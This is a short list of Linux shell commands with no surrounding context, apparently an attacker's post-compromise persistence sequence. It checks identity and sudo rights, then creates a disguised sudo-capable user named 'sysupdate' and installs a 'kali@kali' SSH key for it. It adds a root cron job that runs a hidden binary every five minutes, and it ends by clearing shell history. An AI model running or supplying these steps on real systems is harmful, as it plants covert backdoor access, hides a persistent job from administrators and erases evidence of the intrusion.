id
uname -a
sudo -l
sudo useradd -m -s /bin/bash sysupdate
sudo usermod -aG sudo sysupdate
sudo mkdir -p /home/sysupdate/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKeyOnly kali@kali' | sudo tee /home/sysupdate/.ssh/authorized_keys
echo '*/5 * * * * root /usr/local/lib/.cache/sysupd >/dev/null 2>&1' | sudo tee -a /etc/crontab
history -c
